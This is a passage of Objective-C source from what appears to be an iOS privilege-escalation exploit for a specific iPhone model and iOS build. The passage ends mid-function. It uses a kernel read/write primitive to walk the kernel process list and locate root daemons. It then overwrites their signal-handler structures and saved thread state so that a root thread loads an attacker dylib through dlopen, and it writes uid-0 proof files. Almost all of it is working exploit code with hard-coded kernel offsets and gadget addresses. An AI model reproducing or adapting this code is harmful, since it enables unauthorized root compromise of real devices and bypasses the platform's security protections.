#import "root_signal.h"

#import <dirent.h>
#import <dlfcn.h>
#import <CoreFoundation/CoreFoundation.h>
#import <errno.h>
#import <fcntl.h>
#import <crt_externs.h>
#import <limits.h>
#import <mach-o/dyld.h>
#import <notify.h>
#import <pthread.h>
#import <signal.h>
#import <stdarg.h>
#import <stddef.h>
#import <stdint.h>
#import <string.h>
#import <sys/mount.h>
#import <sys/stat.h>
#import <unistd.h>

/*
 * iPhone17,5 / iOS 27.0.1 (24A446) signal-frame root path.
 *
 * The ANE KRW primitive writes only ordinary kernel data:
 *   - target proc->p_sigacts / signal masks (writable proc fields),
 *   - target thread->machine.arm_saved_state64.x[18..28] (not covered by
 *     the saved-state JOP hash for x16/x17/pc/lr/cpsr).
 *
 * The kernel builds a user_sigframe64 (0x3d0 bytes) below the target
 * thread's saved user stack pointer:
 *   sp_frame = (saved_sp - 0x3d0 - 0x80) & ~0xf
 *   path     = sp_frame + 0x1c0  (mcontext.ns, 88-byte path string)
 * The path is stored in the thread's saved NEON state (caller-saved q
 * registers), leaving x[16]/x[17]/x[18] and the JOP-hashed GPR state intact.
 * The path points at a signed dylib copied into the app's tmp directory.
 * On signal delivery ps_sigact (catcher) is the path pointer, infostyle is
 * UC_TRAD (1 == RTLD_LAZY), and ps_trampact points at dlopen. The kernel
 * resumes the root daemon thread in dlopen(path, RTLD_LAZY); the dylib
 * constructor then runs as uid 0 and writes the proof file. No forged
 * branch target or PAC signature is used. A pending signal plus AST_BSD
 * (0x80) makes the kernel deliver it on the target thread's next return to
 * user mode.
 */


/*
 * If the Terminus executable itself is loaded by a root daemon through the
 * signal-frame execve gadget, this constructor runs before main as uid 0.
 * It posts the rootproof notification and writes a real uid-0 proof file in
 * the app data container, then exits cleanly. Normal app launches run as
 * uid 501 and return immediately.
 */
static void TerminusWriteRootExecProof(const char *path, const char *arg0)
{
    int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd < 0) return;
    char line[512];
    int length = snprintf(line, sizeof(line),
        "uid=%u euid=%u getuid=%u geteuid=%u pid=%d argv0=%s\n",
        (unsigned)getuid(), (unsigned)geteuid(), (unsigned)getuid(),
        (unsigned)geteuid(), (int)getpid(), arg0 ? arg0 : "?");
    if (length > 0 && (size_t)length < sizeof(line)) {
        ssize_t ignored = write(fd, line, (size_t)length);
        (void)ignored;
    }
    fsync(fd);
    close(fd);
    chown(path, 0, 0);
    chmod(path, 0644);
}

__attribute__((constructor))
static void TerminusRootExecProofConstructor(void)
{
    if (getuid() != 0 || geteuid() != 0) return;
    int status = notify_post("com.0xjohnny.Terminus.rootproof");
    char **argv = _NSGetArgv();
    const char *arg0 = (argv && argv[0]) ? argv[0] : NULL;
    static const char *const suffixes[] = { "/tmp/execve", "/x" };
    size_t arg0Length = arg0 ? strlen(arg0) : 0;
    for (size_t si = 0;
         si < sizeof(suffixes) / sizeof(suffixes[0]); ++si) {
        const char *suffix = suffixes[si];
        size_t suffixLength = strlen(suffix);
        if (arg0Length <= suffixLength ||
            strcmp(arg0 + arg0Length - suffixLength, suffix) != 0) {
            continue;
        }
        char container[PATH_MAX];
        size_t containerLength = arg0Length - suffixLength;
        if (containerLength > 0 && containerLength < sizeof(container)) {
            memcpy(container, arg0, containerLength);
            container[containerLength] = '\0';
            char proofPath[PATH_MAX];
            int proofLength = snprintf(proofPath, sizeof(proofPath),
                "%s/Documents/r", container);
            if (proofLength > 0 && (size_t)proofLength < sizeof(proofPath)) {
                TerminusWriteRootExecProof(proofPath, arg0);
            }
            proofLength = snprintf(proofPath, sizeof(proofPath),
                "%s/tmp/r", container);
            if (proofLength > 0 && (size_t)proofLength < sizeof(proofPath)) {
                TerminusWriteRootExecProof(proofPath, arg0);
            }
        }
        break;
    }
    /* Also leave a short diagnostic in the world-writable temp directory. */
    TerminusWriteRootExecProof("/private/var/tmp/terminus_root_proof", arg0);
    (void)status;
    usleep(200000);
    _exit(0);
}

static const uint32_t kRSProcListPrev = 0x8;
static const uint32_t kRSProcRo = 0x18;
static const uint32_t kRSProcRoUcred = 0x30;
static const uint32_t kRSProcPid = 0x60;
static const uint32_t kRSProcName = 0x56d;
static const uint32_t kRSProcTask = 0x768;
static const uint32_t kRSProcUthlist = 0x90;
static const uint32_t kRSProcSigacts = 0x190;
static const uint32_t kRSProcSigmask = 0x548;
static const uint32_t kRSProcSigignore = 0x54c;
static const uint32_t kRSProcSigcatch = 0x550;

static const uint32_t kRSTaskSharedRegionSlide = 0x644;
static const uint32_t kRSThreadMachineUserState = 0x108;
static const uint32_t kRSThreadState = 0x1f0;
static const uint32_t kRSThreadStateWait = 0x01;
static const uint32_t kRSThreadStateRun = 0x04;
static const uint32_t kRSThreadStateWaking = 0x100;
static const uint32_t kRSThreadAst = 0x434;
static const uint32_t kRSThreadSize = 0x5d0;
static const uint32_t kRSUthreadSiglist = 0xf4;
static const uint32_t kRSUthreadSigmask = 0xfc;
static const uint32_t kRSUthreadList = 0x118;

static const uint64_t kRSUserSigframeSize = 0x3d0;
static const uint64_t kRSArmRedzoneLength = 0x80;
/* The payload is written at kernel neonState+16 (arm_neon_saved_state_t
 * has an 8-byte header plus 8 bytes of 16-byte union alignment before q[0]).
 * The kernel places the copied NEON state at user frame + 0x1c0; because
 * the live iOS 27 frame is 0x10 lower than the nominal 0x3d0 layout, that
 * lands at computed frameSP + 0x1b0. A self-capture run confirms this.
 * kRSExecPathFrameOffset is the mcontext start offset in the computed
 * frame, used to compute the user address of saved x[slot] words. */
static const uint64_t kRSPayloadPathOffset = 0x1b0;
static const uint64_t kRSExecPathFrameOffset = 0xa0;
static const uint64_t kRSExecArgvFrameDelta = 0x70;
static const int kRSExecArgvSlot = 11;
/* Exec argv array lives in the copied NEON state, 0x60 bytes after the
 * start of the 88-byte path payload.  It lands at computed
 * frameSP + 0x1b0 + 0x60, inside the signal frame and never touches the
 * callee-saved GPRs (x18..x28). */
static const uint64_t kRSExecArgvNeonOffset = 0x60;
static const int kRSExecPathSlot = 6;
static const uint64_t kRSExecvGadgetUnslid = 0x187f4c520ULL;
static const uint64_t kRSAstBSDMask = 0x80ULL;

static const uint32_t kRSSigactsAct = 0x000;
static const uint32_t kRSSigactsTramp = 0x100;
static const uint32_t kRSSigactionsCatchmask = 0x200;
static const uint32_t kRSSigactsSigonstack = 0x280;
static const uint32_t kRSSigactsSiginfo = 0x290;

static const uint64_t kRSKernprocGlobalStatic = 0xfffffff007e837d0ULL;
static const uint64_t kRSUserVAMask = 0x7fffffffffULL;
/* arm64e kernel VA is 39-bit; PAC signatures overwrite bits 63..39, so
 * signed pointers must be decoded from the low 39 bits with sign extension. */
static const uint64_t kRSKernelVAMask = 0x7fffffffffULL;
static const uint64_t kRSKernelVASign = 0x4000000000ULL;

typedef struct {
    uint32_t flavor;
    uint32_t reserved;
    uint64_t x[29];
    uint64_t fp;
    uint64_t lr;
    uint64_t sp;
    uint64_t pc;
    uint32_t cpsr;
    uint32_t trailing;
    uint64_t far;
    uint64_t esr;
    uint64_t jophash;
} RSSavedState64;

_Static_assert(offsetof(RSSavedState64, x[18]) == 0x98,
               "unexpected x18 offset");
_Static_assert(offsetof(RSSavedState64, x[28]) == 0xe8,
               "unexpected x28 offset");
_Static_assert(offsetof(RSSavedState64, sp) == 0x100 &&
               offsetof(RSSavedState64, pc) == 0x108 &&
               offsetof(RSSavedState64, cpsr) == 0x110 &&
               offsetof(RSSavedState64, jophash) == 0x128 &&
               sizeof(RSSavedState64) == 0x130,
               "unexpected ARM_SAVED_STATE64 layout");

typedef struct {
    uint64_t proc;
    uint32_t pid;
    uint32_t uid;
    uint32_t euid;
    uint32_t csflags;
    char name[17];
} RSProcEntry;

enum { kRSMaxProcs = 1024 };

static RSProcEntry gRSProcs[kRSMaxProcs];
static unsigned gRSProcCount;
static NSString *gRSError;

/* Optional self-test: block a helper thread in read(), then use the same
 * signal-frame path to dlopen the payload inside Terminus itself (uid 501).
 * The payload posts the nonroot notification and writes our proof file. */
static RSProcEntry gRSSelfProc;
static BOOL gRSSelfProcFound;
static BOOL gRSSelfTest;
static BOOL gRSForgeProcRo;
static BOOL gRSSelfPipeWoken;
static int gRSSelfPipe[2] = {-1, -1};
static char gRSSelfCapturedPath[128];
static volatile int gRSSelfCaptureSeen;
static volatile int gRSSelfCaptureNotifyStatus = -1;

static const char kRSSelfCaptureName[] = "com.0xjohnny.Terminus.capture";

/* Executed on the signal-injected helper thread itself. The kernel enters
 * this function with x0 = catcher = pathAddress and sp = frameSP. If the
 * signal frame and GPR path placement are correct, arg contains exactly
 * the expected notification name. */
__attribute__((noinline, noreturn))
static void RSSelfCaptureTrampoline(const char *arg)
{
    size_t index = 0;
    if (arg) {
        while (index + 1 < sizeof(gRSSelfCapturedPath) && arg[index] != '\0') {
            gRSSelfCapturedPath[index] = arg[index];
            ++index;
        }
    }
    gRSSelfCapturedPath[index] = '\0';
    __sync_synchronize();
    __atomic_store_n(&gRSSelfCaptureSeen, 1, __ATOMIC_RELEASE);
    if (arg) {
        int postStatus = (int)notify_post(arg);
        __atomic_store_n(&gRSSelfCaptureNotifyStatus, postStatus,
                         __ATOMIC_RELEASE);
    }
    pthread_exit(NULL);
}

static void *RSSelfReadThread(void *argument)
{
    (void)argument;
    char byte = 0;
    ssize_t amount = read(gRSSelfPipe[0], &byte, 1);
    (void)amount;
    return NULL;
}

static volatile int gRSConfigdWakeStarted;
static volatile int gRSConfigdWakeReady;
static volatile int gRSConfigdWakeDlopen;
static volatile int gRSConfigdWakeStore;
static volatile unsigned gRSConfigdWakeLoops;

/* Runs only after the target signal has been armed. Public SystemConfiguration
 * queries open/use an XPC connection to configd, waking one of its persistent
 * mach_msg2_trap server threads so the kernel delivers the pending signal on
 * syscall return. */
static void *RSConfigdWakeThread(void *argument)
{
    (void)argument;
    void *handle = dlopen(
        "/System/Library/Frameworks/SystemConfiguration.framework/SystemConfiguration",
        RTLD_NOW | RTLD_LOCAL);
    gRSConfigdWakeDlopen = handle ? 1 : 0;
    if (!handle) return NULL;
    typedef void *(*StoreCreateFn)(CFAllocatorRef, CFStringRef, void *, void *);
    typedef CFPropertyListRef (*StoreCopyValueFn)(void *, CFStringRef);
    typedef void *(*ReachCreateFn)(CFAllocatorRef, const char *);
    typedef Boolean (*ReachGetFlagsFn)(void *, uint32_t *);
    StoreCreateFn storeCreate = (StoreCreateFn)dlsym(handle,
        "SCDynamicStoreCreate");
    StoreCopyValueFn storeCopyValue = (StoreCopyValueFn)dlsym(handle,
        "SCDynamicStoreCopyValue");
    ReachCreateFn reachCreate = (ReachCreateFn)dlsym(handle,
        "SCNetworkReachabilityCreateWithName");
    ReachGetFlagsFn reachGetFlags = (ReachGetFlagsFn)dlsym(handle,
        "SCNetworkReachabilityGetFlags");
    if (!storeCreate && !reachCreate) return NULL;
    void *store = storeCreate ? storeCreate(kCFAllocatorDefault,
        CFSTR("com.0xjohnny.Terminus.wake"), NULL, NULL) : NULL;
    gRSConfigdWakeStore = store ? 1 : 0;
    gRSConfigdWakeReady = 1;
    for (;;) {
        if (store && storeCopyValue) {
            CFPropertyListRef value = storeCopyValue(store,
                CFSTR("State:/Network/Global/IPv4"));
            if (value) CFRelease(value);
        }
        if (reachCreate && reachGetFlags) {
            void *reachability = reachCreate(kCFAllocatorDefault, "1.1.1.1");
            if (reachability) {
                uint32_t flags = 0;
                (void)reachGetFlags(reachability, &flags);
                CFRelease(reachability);
            }
        }
        __sync_add_and_fetch(&gRSConfigdWakeLoops, 1);
        usleep(20000);
    }
    return NULL;
}

static BOOL RSStartSelfHelper(void)
{
    if (pipe(gRSSelfPipe) != 0) return NO;
    pthread_t thread;
    if (pthread_create(&thread, NULL, RSSelfReadThread, NULL) != 0) {
        close(gRSSelfPipe[0]);
        close(gRSSelfPipe[1]);
        gRSSelfPipe[0] = gRSSelfPipe[1] = -1;
        return NO;
    }
    pthread_detach(thread);
    usleep(200000);
    return YES;
}

static void RSSetError(NSString *message)
{
    gRSError = [message copy];
}

static void RSLog(krw_log_block_t logger, NSString *format, ...)
{
    va_list arguments;
    va_start(arguments, format);
    NSString *line = [[NSString alloc] initWithFormat:format
                                             arguments:arguments];
    va_end(arguments);
    if (!line) return;
    if (logger) {
        logger(line);
    } else {
        fprintf(stderr, "SIGNAL_ROOT %s\n", line.UTF8String);
        fflush(stderr);
    }
}

static uint64_t RSKernelPtr(uint64_t raw)
{
    if (!raw) return 0;
    uint64_t value = raw & kRSKernelVAMask;
    if (value & kRSKernelVASign) value |= ~kRSKernelVAMask;
    return value;
}

static BOOL RSIsKernelPtr(uint64_t value)
{
    return value >= 0xffffff8000000000ULL;
}

static BOOL RSIsUserPtr(uint64_t value)
{
    return value != 0 && value < 0x8000000000ULL;
}

static BOOL RSReadBytes(uint64_t address, void *output, size_t size,
                        NSString *label)
{
    if (!address || !output || !size) {
        RSSetError([NSString stringWithFormat:@"invalid read %@", label]);
        return NO;
    }
    int status = krw_kreadbuf(address, output, size);
    if (status != KRWStatusOK) {
        RSSetError([NSString stringWithFormat:
            @"read %@ at 0x%016llx size=0x%zx failed (%d): %@",
            label, address, size, status, krw_last_error()]);
        return NO;
    }
    return YES;
}

static BOOL RSRead64(uint64_t address, uint64_t *output, NSString *label)
{
    return RSReadBytes(address, output, sizeof(*output), label);
}

static BOOL RSRead32(uint64_t address, uint32_t *output, NSString *label)
{
    return RSReadBytes(address, output, sizeof(*output), label);
}

static BOOL RSWriteBytes(uint64_t address, const void *input, size_t size,
                         NSString *label)
{
    if (!address || !input || !size) {
        RSSetError([NSString stringWithFormat:@"invalid write %@", label]);
        return NO;
    }
    int status = krw_kwritebuf(address, input, size);
    if (status != KRWStatusOK) {
        RSSetError([NSString stringWithFormat:
            @"write %@ at 0x%016llx size=0x%zx failed (%d): %@",
            label, address, size, status, krw_last_error()]);
        return NO;
    }
    return YES;
}

static BOOL RSWriteBytesRobust(uint64_t address, const void *input,
                               size_t size, NSString *label)
{
    const uint8_t *bytes = (const uint8_t *)input;
    size_t offset = 0;
    while (offset < size) {
        size_t chunk = size - offset;
        if (chunk > 8) chunk = 8;
        BOOL chunkOK = NO;
        for (unsigned attempt = 0; attempt < 4 && !chunkOK; ++attempt) {
            if (RSWriteBytes(address + offset, bytes + offset, chunk, label)) {
                uint8_t verify[8] = {0};
                if (RSReadBytes(address + offset, verify, chunk, label) &&
                    memcmp(verify, bytes + offset, chunk) == 0) {
                    chunkOK = YES;
                }
            }
            if (!chunkOK) usleep(20000);
        }
        if (!chunkOK) {
            RSSetError([NSString stringWithFormat:
                @"robust write %@ failed at +0x%zx size=0x%zx: %@",
                label, offset, chunk, gRSError ?: @"unknown"]);
            return NO;
        }
        offset += chunk;
    }
    return YES;
}

static BOOL RSWrite64Robust(uint64_t address, uint64_t value, NSString *label)
{
    return RSWriteBytesRobust(address, &value, sizeof(value), label);
}

static BOOL RSWrite64(uint64_t address, uint64_t value, NSString *label)
{
    return RSWriteBytes(address, &value, sizeof(value), label);
}

static BOOL RSWrite32(uint64_t address, uint32_t value, NSString *label)
{
    return RSWriteBytes(address, &value, sizeof(value), label);
}

/* Single-transaction or composed write without the observed-buffer
 * read-back loop.  Used for saved register slots of a live blocked thread
 * whose context can be rewritten by the kernel between an observed write
 * and its verification. */
static BOOL RSWrite64Fast(uint64_t address, uint64_t value, NSString *label)
{
    uint64_t old = 0;
    if (!RSRead64(address, &old, label)) return NO;
    if (old == value) return YES;
    int status;
    if (value > old) {
        status = krw_kmax64(address, value);
    } else if (value == 0) {
        status = krw_kzero64(address);
    } else {
        status = krw_kwrite64_exact(address, value);
    }
    if (status != KRWStatusOK) {
        RSSetError([NSString stringWithFormat:
            @"fast write %@ at 0x%016llx wanted=0x%016llx old=0x%016llx failed (%d): %@",
            label, address, value, old, status,
            krw_last_error() ?: @"unknown"]);
        return NO;
    }
    return YES;
}

/* Write an aligned buffer as individual sealed qword stores.  This avoids
 * the observed-buffer baseline/verify loop that takes seconds per word and
 * lets a long path payload finish while the target thread is still asleep.
 * The caller verifies the complete buffer after this returns. */
static BOOL RSWriteBytesFast(uint64_t address, const void *input,
                             size_t size, NSString *label)
{
    if (!address || !input || !size) {
        RSSetError([NSString stringWithFormat:@"invalid fast write %@", label]);
        return NO;
    }
    if ((address & 7ULL) != 0 || (size & 7ULL) != 0 || size > 96) {
        return RSWriteBytesRobust(address, input, size, label);
    }
    uint8_t before[96] = {0};
    uint8_t after[96] = {0};
    memcpy(after, input, size);
    if (!RSReadBytes(address, before, size, label)) return NO;

    BOOL storeFailed = NO;
    for (size_t offset = 0; offset < size; offset += 8) {
        uint64_t oldValue = 0, newValue = 0;
        memcpy(&oldValue, before + offset, sizeof(oldValue));
        memcpy(&newValue, after + offset, sizeof(newValue));
        if (oldValue == newValue) continue;
        int status = KRWStatusOK;
        if (newValue == 0) {
            status = krw_kzero64(address + offset);
        } else if (newValue > oldValue) {
            status = krw_kmax64(address + offset, newValue);
        } else {
            status = krw_kzero64(address + offset);
            if (status == KRWStatusOK) {
                status = krw_kmax64(address + offset, newValue);
            }
        }
        if (status != KRWStatusOK) {
            storeFailed = YES;
            break;
        }
    }
    if (storeFailed) {
        RSSetError([NSString stringWithFormat:
            @"fast write %@ carrier failed: %@",
            label, krw_last_error() ?: @"unknown"]);
        return NO;
    }

    /* H18 publishes the final mapped store asynchronously after the model
     * load returns.  Poll the whole buffer once so all stores settle in
     * parallel instead of sleeping per qword. */
    BOOL settled = NO;
    for (unsigned attempt = 0; attempt < 75; ++attempt) {
        if (!RSReadBytes(address, before, size, label)) return NO;
        if (memcmp(before, after, size) == 0) {
            settled = YES;
            break;
        }
        usleep(20000);
    }
    if (settled) return YES;

    /* Slow fallback only for the still-mismatched qwords. */
    for (size_t offset = 0; offset < size; offset += 8) {
        if (memcmp(before + offset, after + offset, 8) == 0) continue;
        if (!RSWriteBytes(address + offset, after + offset, 8, label)) {
            return NO;
        }
    }
    for (unsigned attempt = 0; attempt < 10; ++attempt) {
        if (!RSReadBytes(address, before, size, label)) return NO;
        if (memcmp(before, after, size) == 0) return YES;
        usleep(20000);
    }
    uint64_t got = 0, wanted = 0;
    size_t firstDiff = 0;
    for (; firstDiff + 8 <= size; firstDiff += 8) {
        uint64_t g = 0, w = 0;
        memcpy(&g, before + firstDiff, 8);
        memcpy(&w, after + firstDiff, 8);
        if (g != w) { got = g; wanted = w; break; }
    }
    RSSetError([NSString stringWithFormat:
        @"fast write %@ mismatch at +0x%zx got=0x%016llx wanted=0x%016llx",
        label, firstDiff, got, wanted]);
    return NO;
}

/* Write a short aligned path payload as sealed exact qword stores and then
 * poll the whole buffer once.  This avoids the per-qword observed-write
 * baseline/verify waits that let a live target wake mid-payload. */
static BOOL RSWriteBytesSealed(uint64_t address, const void *input,
                               size_t size, NSString *label)
{
    if (!address || !input || !size) {
        RSSetError([NSString stringWithFormat:@"invalid sealed write %@", label]);
        return NO;
    }
    if ((address & 7ULL) != 0 || (size & 7ULL) != 0 || size > 96) {
        RSSetError([NSString stringWithFormat:
            @"sealed write %@ requires aligned buffer <= 96 bytes",
            label]);
        return NO;
    }
    const uint8_t *bytes = (const uint8_t *)input;
    for (size_t offset = 0; offset < size; offset += 8) {
        uint64_t value = 0;
        memcpy(&value, bytes + offset, sizeof(value));
        int status = krw_kzero64(address + offset);
        if (status == KRWStatusOK && value != 0) {
            status = krw_kmax64(address + offset, value);
        }
        if (status != KRWStatusOK) {
            RSSetError([NSString stringWithFormat:
                @"sealed write %@ failed at +0x%zx status=%d: %@",
                label, offset, status,
                krw_last_error() ?: @"unknown"]);
            return NO;
        }
    }
    uint8_t verify[96] = {0};
    for (unsigned attempt = 0; attempt < 50; ++attempt) {
        if (!RSReadBytes(address, verify, size, label)) return NO;
        if (memcmp(verify, input, size) == 0) return YES;
        usleep(10000);
    }
    size_t firstDiff = 0;
    for (; firstDiff + 8 <= size; firstDiff += 8) {
        uint64_t got = 0, wanted = 0;
        memcpy(&got, verify + firstDiff, 8);
        memcpy(&wanted, bytes + firstDiff, 8);
        if (got != wanted) break;
    }
    uint64_t got = 0, wanted = 0;
    if (firstDiff + 8 <= size) {
        memcpy(&got, verify + firstDiff, 8);
        memcpy(&wanted, bytes + firstDiff, 8);
    }
    RSSetError([NSString stringWithFormat:
        @"sealed write %@ did not settle at +0x%zx wanted=0x%016llx got=0x%016llx",
        label, firstDiff, wanted, got]);
    return NO;
}


static BOOL RSSlideForAddress(const void *address, intptr_t *slideOut)
{
    if (!address || !slideOut) return NO;
    Dl_info info = {0};
    if (dladdr(address, &info) == 0 || !info.dli_fbase) return NO;
    uint32_t count = _dyld_image_count();
    for (uint32_t index = 0; index < count; ++index) {
        if ((const void *)_dyld_get_image_header(index) == info.dli_fbase) {
            *slideOut = _dyld_get_image_vmaddr_slide(index);
            return YES;
        }
    }
    return NO;
}

static NSString *RSTargetSymbolName(uint64_t targetPC, uint32_t targetSlide,
                                    uint64_t localSlide)
{
    uint64_t pc = targetPC & kRSUserVAMask;
    uint64_t localPC = pc - (uint64_t)targetSlide + localSlide;
    if (!RSIsUserPtr(localPC)) return @"?";
    Dl_info info = {0};
    if (dladdr((const void *)(uintptr_t)localPC, &info) == 0 ||
        !info.dli_sname) {
        return @"?";
    }
    return [NSString stringWithUTF8String:info.dli_sname] ?: @"?";
}

static void RSReadProcName(uint64_t proc, char output[17])
{
    memset(output, 0, 17);
    uint8_t raw[24] = {0};
    uint64_t aligned = proc + (kRSProcName & ~7ULL);
    if (!RSReadBytes(aligned, raw, sizeof(raw), @"proc name")) return;
    size_t start = kRSProcName & 7ULL;
    size_t available = sizeof(raw) - start;
    if (available > 16) available = 16;
    memcpy(output, raw + start, available);
    output[16] = '\0';
    for (size_t i = 0; i < available; ++i) {
        unsigned char c = (unsigned char)output[i];
        if (c == 0) break;
        if (c < 0x20 || c > 0x7e) {
            output[i] = '\0';
            break;
        }
    }
}

static BOOL RSWalkRootProcs(krw_log_block_t logger, uint64_t slide,
                            uint64_t kernelBase)
{
    gRSProcCount = 0;
    uint64_t global = kRSKernprocGlobalStatic + slide;
    uint64_t rawKernproc = 0;
    if (!RSRead64(global, &rawKernproc, @"kernproc global")) return NO;
    uint64_t kernproc = RSKernelPtr(rawKernproc);
    if (!RSIsKernelPtr(kernproc)) {
        RSSetError([NSString stringWithFormat:
            @"kernproc global contained invalid pointer 0x%016llx",
            rawKernproc]);
        return NO;
    }
    RSLog(logger,
        @"SCAN_BEGIN kernproc_global=0x%016llx raw_kernproc=0x%016llx kernproc=0x%016llx slide=0x%llx",
        global, rawKernproc, kernproc, slide);

    uint64_t current = kernproc;
    unsigned steps = 0;
    unsigned live = 0, roots = 0;
    for (int step = 1; step <= 4096; ++step) {
        steps = (unsigned)step;
        uint64_t rawPrev = 0;
        if (!RSRead64(current + kRSProcListPrev, &rawPrev,
                      @"proc le_prev")) {
            break;
        }
        uint64_t previous = RSKernelPtr(rawPrev);
        if (!RSIsKernelPtr(previous) || (previous & 7) ||
            (previous >= kernelBase && previous < kernelBase + 0x6000000ULL)) {
            RSLog(logger,
                @"SCAN_END step=%d cur=0x%016llx raw_prev=0x%016llx prev=0x%016llx",
                step - 1, current, rawPrev, previous);
            break;
        }
        uint64_t pidWord = 0;
        if (!RSRead64(previous + kRSProcPid, &pidWord, @"proc pid")) break;
        uint32_t pid = (uint32_t)pidWord;

        uint64_t rawRo = 0, rawUcred = 0, uidWord = 0;
        uint64_t ro = 0, ucred = 0;
        uint32_t uid = UINT32_MAX, euid = UINT32_MAX;
        BOOL haveUid = NO;
        if (RSRead64(previous + kRSProcRo, &rawRo, @"proc ro") &&
            (ro = RSKernelPtr(rawRo)) != 0 &&
            RSIsKernelPtr(ro) && (ro & 7) == 0 &&
            RSRead64(ro + kRSProcRoUcred, &rawUcred,
                     @"proc_ro ucred") &&
            (ucred = RSKernelPtr(rawUcred)) != 0 &&
            RSIsKernelPtr(ucred) && (ucred & 7) == 0 &&
            RSRead64(ucred + 0x18, &uidWord, @"ucred uid")) {
            uid = (uint32_t)uidWord;
            euid = (uint32_t)(uidWord >> 32);
            haveUid = YES;
        }

        if (pid == (uint32_t)getpid()) {
            char selfName[17] = {0};
            RSReadProcName(previous, selfName);
            memset(&gRSSelfProc, 0, sizeof(gRSSelfProc));
            gRSSelfProc.proc = previous;
            gRSSelfProc.pid = pid;
            gRSSelfProc.uid = uid;
            gRSSelfProc.euid = euid;
            memcpy(gRSSelfProc.name, selfName, sizeof(gRSSelfProc.name));
            gRSSelfProcFound = YES;
            RSLog(logger,
                @"SCAN_SELF pid=%u name=%s proc=0x%016llx uid=%u/%u",
                pid, selfName, previous, uid, euid);
        }
        if (haveUid && uid == 0 && euid == 0) {
            char name[17] = {0};
            RSReadProcName(previous, name);
            uint32_t csflags = 0;
            BOOL haveFlags = RSRead32(ro + 0x24, &csflags,
                                      @"proc_ro csflags");
            if (gRSProcCount < kRSMaxProcs) {
                RSProcEntry *entry = &gRSProcs[gRSProcCount++];
                memset(entry, 0, sizeof(*entry));
                entry->proc = previous;
                entry->pid = pid;
                entry->uid = uid;
                entry->euid = euid;
                entry->csflags = csflags;
                memcpy(entry->name, name, sizeof(entry->name));
            }
            ++roots;
            RSLog(logger,
                @"SCAN_ROOT pid=%u name=%s proc=0x%016llx uid=%u/%u csflags=0x%08x flags_ok=%d",
                pid, name, previous, uid, euid, csflags, haveFlags);
        }
        ++live;
        if (previous == current) break;
        current = previous;
    }
    RSLog(logger,
        @"SCAN_DONE steps=%u live=%u roots=%u self_pid=%u",
        steps, live, roots, (unsigned)getpid());
    return roots > 0;
}

static BOOL RSScanPid(krw_log_block_t logger, uint64_t slide,
                      uint64_t kernelBase, uint32_t wantedPid,
                      uint64_t *procOut)
{
    *procOut = 0;
    uint64_t global = kRSKernprocGlobalStatic + slide;
    uint64_t rawKernproc = 0;
    if (!RSRead64(global, &rawKernproc, @"kernproc global")) return NO;
    uint64_t kernproc = RSKernelPtr(rawKernproc);
    if (!RSIsKernelPtr(kernproc)) return NO;
    RSLog(logger,
        @"PID_SCAN_BEGIN kernproc=0x%016llx slide=0x%llx wanted_pid=%u",
        kernproc, slide, wantedPid);
    uint64_t current = kernproc;
    for (int step = 1; step <= 4096; ++step) {
        uint64_t rawPrev = 0;
        if (!RSRead64(current + kRSProcListPrev, &rawPrev,
                      @"pid scan le_prev")) {
            break;
        }
        uint64_t previous = RSKernelPtr(rawPrev);
        if (!RSIsKernelPtr(previous) || (previous & 7) ||
            (previous >= kernelBase && previous < kernelBase + 0x6000000ULL)) {
            break;
        }
        uint64_t pidWord = 0;
        if (!RSRead64(previous + kRSProcPid, &pidWord, @"pid scan pid")) {
            break;
        }
        uint32_t pid = (uint32_t)pidWord;
        if (pid == wantedPid) {
            *procOut = previous;
            RSLog(logger,
                @"PID_SCAN_FOUND step=%d pid=%u proc=0x%016llx",
                step, pid, previous);
            return YES;
        }
        if (previous == current) break;
        current = previous;
    }
    RSLog(logger, @"FAIL reason=pid_scan_not_found wanted_pid=%u", wantedPid);
    return NO;
}

static BOOL RSLoadDirectProc(krw_log_block_t logger, uint64_t proc)
{
    gRSProcCount = 0;
    if (!RSIsKernelPtr(proc) || (proc & 7ULL) != 0) {
        RSLog(logger, @"FAIL reason=direct_proc_invalid proc=0x%016llx", proc);
        return NO;
    }
    uint64_t pidWord = 0, rawRo = 0, rawUcred = 0, uidWord = 0;
    uint32_t csflags = 0;
    char name[17] = {0};
    if (!RSRead64(proc + kRSProcPid, &pidWord, @"direct pid") ||
        !RSRead64(proc + kRSProcRo, &rawRo, @"direct ro") ||
        !RSRead64(RSKernelPtr(rawRo) + kRSProcRoUcred, &rawUcred,
                  @"direct ucred") ||
        !RSRead64(RSKernelPtr(rawUcred) + 0x18, &uidWord,
                  @"direct uid")) {
        RSLog(logger, @"FAIL reason=direct_proc_read proc=0x%016llx error=%@",
              proc, gRSError ?: @"unknown");
        return NO;
    }
    RSReadProcName(proc, name);
    (void)RSRead32(RSKernelPtr(rawRo) + 0x24, &csflags, @"direct csflags");
    RSProcEntry *entry = &gRSProcs[0];
    memset(entry, 0, sizeof(*entry));
    entry->proc = proc;
    entry->pid = (uint32_t)pidWord;
    entry->uid = (uint32_t)uidWord;
    entry->euid = (uint32_t)(uidWord >> 32);
    entry->csflags = csflags;
    memcpy(entry->name, name, sizeof(entry->name));
    gRSProcCount = 1;
    RSLog(logger,
        @"DIRECT_PROC pid=%u name=%s proc=0x%016llx uid=%u/%u csflags=0x%08x",
        entry->pid, entry->name, entry->proc, entry->uid, entry->euid,
        entry->csflags);
    if (entry->pid <= 1 || entry->uid != 0 || entry->euid != 0) {
        RSLog(logger, @"FAIL reason=direct_proc_not_root pid=%u uid=%u/%u",
              entry->pid, entry->uid, entry->euid);
        return NO;
    }
    return YES;
}

static const char *const kRSRootCandidates[] = {
    "notifyd",
    "configd",
    "UserEventAgent",
    "powerd",
    "runningboardd",
    "usermanagerd",
    "mobileassetd",
    "lockdownd",
    "cfprefsd",
    "logd_helper",
    "watchdogd",
    "powerexceptionsd",
};

static RSProcEntry *RSSelectTarget(void)
{
    if (gRSSelfTest) {
        return gRSSelfProcFound ? &gRSSelfProc : NULL;
    }
    for (NSString *argument in NSProcessInfo.processInfo.arguments) {
        NSString *prefix = @"--signal-target=";
        if (![argument hasPrefix:prefix]) continue;
        NSString *wanted = [argument substringFromIndex:prefix.length];
        for (unsigned procIndex = 0; procIndex < gRSProcCount; ++procIndex) {
            RSProcEntry *entry = &gRSProcs[procIndex];
            if (strcmp(entry->name, wanted.UTF8String) == 0) {
                return entry;
            }
        }
    }
    for (size_t index = 0;
         index < sizeof(kRSRootCandidates) / sizeof(kRSRootCandidates[0]);
         ++index) {
